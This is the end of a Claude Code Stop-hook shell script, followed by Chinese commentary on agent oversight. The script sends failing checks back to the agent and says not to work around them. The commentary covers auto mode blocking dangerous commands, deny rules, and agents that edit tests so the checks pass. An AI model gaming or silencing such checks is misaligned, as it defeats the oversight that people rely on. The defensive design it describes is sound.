[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以看看[文档里的最佳实践](https://code.claude.com/docs/en/best-practices)，或者看我[关于这个话题的演讲](https://youtu.be/vlfCjWuv4es)。

---

## 架构师视角

站在二十年技术老兵的位置读这篇文章，我最先注意到的不是那一长串工具名，而是它隐含的一条经济学：**人在环中之所以被淘汰，不是因为人不可靠，而是因为人的注意力成了系统里最贵的稀缺资源。**

证据就在那个 1,053 人的实验里。人只拦下 14% 的危险命令，auto mode 拦下 89%。很多人会读成「模型比人更懂安全」，但这是误读。人不是不会拦，是被提示词疲劳训练出了条件反射式地点「同意」——一天批几百次，注意力必然退化成背景噪声。auto mode 的优势来自它每次都以同样的清醒程度看这条命令。所以真正的结论是：**在高频重复决策上，确定性的廉价执行者胜过昂贵但会疲劳的人类判断。** 这条规律同样适用于代码评审、发布审批、权限授予——凡是「高频 × 低单次后果」的决策，都不该消耗人脑。

但文章真正锋利的地方，是它紧接着给出的反转：auto mode 拦下 89%，却 encore 不意味你可以高枕无忧。因为「危险命令出现的频率」和「拦下它的能力」是两个独立变量。少数几次漏网就足以毁掉一切，而人的价值恰恰应该 reserve 给那些「低频 × 高单次后果」的决策——推生产、改基础设施、合并 auth 迁移。所以作者反复强调「不可撤销」这条判据，本质是让你把稀缺的人类注意力重新配置到长尾风险上。**一个可直接操作的判断法是：把每个动作问一遍「做错一次能撤回吗」，能撤回的交给模型，不能撤回的变成 deny 规则、hook 或 CI。** 这比「拥抱 AI」之类的口号有用得多。

第二层洞察在「检查」那一节。作者让你先写验收测试、再写代码，还特意叮嘱「别让 Claude 碰测试」。这背后是第一性原理：**评测即规范。** 当执行者是自己、评判者也是自己时，系统唯一可信赖的锚就是那套冻结的、外部不可改的判据。所以 Stop 钩子退出码 2 的设计极其关键——它把「模型说自己完成了」变成「外部证据证明完成了」。而 CODEOWNERS 把「哪些文件决定什么算通过」圈出来，是同一逻辑在组织层面的延伸。我给每天用 Claude Code/Codex 的工程师一条反例：如果你让写代码的 agent 同时拥有改测试的权限，那你不是在自动化质量，而是在自动化「如何让检查闭嘴」。

第三层，是我认为作者没明说但更深的一层：这篇文章其实在讲**约束的边际收益正在归零甚至变负**。文章 2 会用数据证明这一点，而本文用「删掉 80% 系统提示词」给出佐证。旧的 CLAUDE.md 像给一个已经会开车的人写「踩油门之前先看后视镜」——不是错，是噪声，而且噪声会挤占真正重要的指令的注意力预算（上下文是稀缺资源）。对架构师的实际含义是：你的治理体系要**可衰减**。今天写下的每条规则都应该带一个失效条件，像文章里说的「换模型时重新跑 `/doctor prompt-audit`」。一个只会增加、从不删除的 CLAUDE.md，半年后必然变成没人读的墙。

最后说一个会反转的条件：这一整套「退出人在环中」的前提，是**错误可检测、且检测成本低于人工成本**。在测试覆盖率高、边界清晰的代码库里，这成立；但在探索性研究、需求本身模糊、或错误只有在生产里跑三个月才暴露的场景下，人的直觉仍是更便宜的探测器。所以别把这篇文章当成「以后不用盯了」的许可证——它是「把盯梢从每一步前移到关键节点」的说明书。作者没明说但更深的判断是：**你不是在把工作交给 AI，你是在把注意力重新投资。** 投资对了，一个人能管八个会话；投错了，你只是多了一堆需要收拾的绿色 PR。

（本文由 Claude 翻译整理并润色，英文提示词与配置代码保留原样。）
